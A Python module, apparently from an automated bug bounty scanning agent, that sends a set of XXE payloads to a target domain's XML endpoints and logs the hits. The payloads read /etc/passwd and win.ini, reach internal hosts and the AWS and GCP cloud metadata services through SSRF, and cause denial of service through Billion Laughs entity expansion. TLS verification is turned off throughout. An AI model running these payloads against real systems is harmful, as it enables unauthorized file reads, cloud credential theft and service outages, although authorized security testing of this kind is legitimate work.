"""
Bug Bounty Agent - XXE (XML External Entity) Attack Module
Read files, SSRF, DoS via XML parsers. Classic but still everywhere.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# XXE payloads for different scenarios
XXE_PAYLOADS = {
    "file_read_linux": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
        "detect": "root:x:0:0",
        "severity": "critical",
        "desc": "XXE reads /etc/passwd",
    },
    "file_read_windows": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>',
        "detect": "[fonts]",
        "severity": "critical",
        "desc": "XXE reads win.ini",
    },
    "ssrf_localhost": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><root>&xxe;</root>',
        "detect": None,  # Any response change
        "severity": "high",
        "desc": "XXE SSRF to localhost",
    },
    "ssrf_metadata_aws": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
        "detect": "ami-id",
        "severity": "critical",
        "desc": "XXE SSRF to AWS metadata",
    },
    "ssrf_metadata_gcp": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/">]><root>&xxe;</root>',
        "detect": None,
        "severity": "critical",
        "desc": "XXE SSRF to GCP metadata",
    },
    "billion_laughs": {
        "payload": '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]><root>&lol3;</root>',
        "detect": None,
        "severity": "medium",
        "desc": "Billion Laughs DoS (entity expansion)",
    },
    "parameter_entity": {
        "payload": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'file:///nonexistent/&xxe;\'>">%eval;%exfil;]><root>test</root>',
        "detect": None,
        "severity": "high",
        "desc": "Parameter entity injection (blind XXE)",
    },
    "xinclude": {
        "payload": '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>',
        "detect": "root:x:0:0",
        "severity": "critical",
        "desc": "XInclude attack (no DOCTYPE needed)",
    },
}

# Content types that accept XML
XML_CONTENT_TYPES = [
    "application/xml",
    "text/xml",
    "application/soap+xml",
    "application/xhtml+xml",
    "application/rss+xml",
    "application/atom+xml",
]


async def hunt_xxe(domain: str, endpoints: list = None, forms: list = None) -> dict:
    """Full XXE hunting pipeline."""
    results = {"findings": [], "tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            r = await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Collect endpoints to test
    test_urls = []
    if endpoints:
        test_urls.extend(endpoints[:15])
    if forms:
        for f in forms[:10]:
            action = f.get("action", "")
            if action:
                test_urls.append(action)

    # Also try common XML-accepting endpoints
    xml_paths = [
        "/api/xml", "/xml", "/soap", "/wsdl", "/xmlrpc.php",
        "/api/import", "/import", "/upload", "/api/upload",
        "/api/v1/import", "/rest/xml", "/service", "/ws",
    ]
    for path in xml_paths:
        test_urls.append(f"{base_url}{path}")

    seen = set()

    async def test_xxe(url: str, payload_name: str, payload_info: dict):
        async with sem:
            key = f"{url}:{payload_name}"
            if key in seen:
                return
            seen.add(key)

            payload = payload_info["payload"]
            detect = payload_info["detect"]
            severity = payload_info["severity"]
            desc = payload_info["desc"]

            for ct in XML_CONTENT_TYPES[:2]:  # Test XML and text/xml
                try:
                    resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url,
                        content=payload.encode(),
                        headers={"Content-Type": ct},
                    )
                    results["tested"] += 1
                    body = resp.content.decode('utf-8', errors='replace')

                    # Check for detection string
                    if detect and detect in body:
                        results["findings"].append({
                            "type": f"XXE ({desc})",
                            "severity": severity,
                            "location": url,
                            "evidence": f"XXE payload triggered. Detection string '{detect}' found in response.",
                            "payload": payload[:120],
                            "remediation": "Disable external entity processing in XML parser. Use JSON instead of XML where possible.",
                        })
                        return

                    # Check for error-based XXE (parser errors that leak info)
                    xxe_error_patterns = [
                        r"SYSTEM\s+\"file:", r"entity.*not\s+found", r"parser\s+error",
                        r"xml.*parsing.*error", r"external\s+entity",
                        r"DOCTYPE.*not\s+allowed", r"entity.*expansion",
                    ]
                    for pat in xxe_error_patterns:
                        if re.search(pat, body, re.I):
                            results["findings"].append({
                                "type": "XXE Parser Error (Information Leak)",
                                "severity": "medium",
                                "location": url,
                                "evidence": f"XML parser error exposed: matches pattern '{pat}'. Parser processes external entities.",
                                "payload": payload[:120],
                                "remediation": "Disable external entities. Suppress parser error messages in production.",
                            })
                            return

                    # Billion laughs: check for timeout or very slow response
                    if payload_name == "billion_laughs" and resp.status_code == 500:
                        results["findings"].append({
                            "type": "XXE Billion Laughs (DoS)",
                            "severity": "medium",
                            "location": url,
                            "evidence": "Server returned 500 on entity expansion payload. Likely vulnerable to XML bomb DoS.",
                            "payload": "Billion Laughs (exponential entity expansion)",
                            "remediation": "Set entity expansion limits. Disable DTD processing.",
                        })
                        return

                except httpx.TimeoutException:
                    if payload_name == "billion_laughs":
                        results["findings"].append({
                            "type": "XXE Billion Laughs (DoS)",
                            "severity": "medium",
                            "location": url,
                            "evidence": "Server timed out on entity expansion payload. Vulnerable to XML bomb DoS.",
                            "payload": "Billion Laughs (exponential entity expansion)",
                            "remediation": "Set entity expansion limits. Disable DTD processing.",
                        })
                        return
                except Exception:
                    pass

    # Also check if any endpoint accepts XML by sending a simple XML body
    async def probe_xml_accept(url: str):
        async with sem:
            simple_xml = '<?xml version="1.0"?><root><test>1</test></root>'
            try:
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                    url,
                    content=simple_xml.encode(),
                    headers={"Content-Type": "application/xml"},
                )
                results["tested"] += 1

                # If server processes it (not just 415 Unsupported Media Type)
                if resp.status_code not in [415, 405, 404, 400]:
                    # This endpoint accepts XML -- test all payloads
                    for pname, pinfo in XXE_PAYLOADS.items():
                        await test_xxe(url, pname, pinfo)
            except Exception:
                pass

    tasks = [probe_xml_accept(url) for url in test_urls[:20]]
    await asyncio.gather(*tasks)

    return results
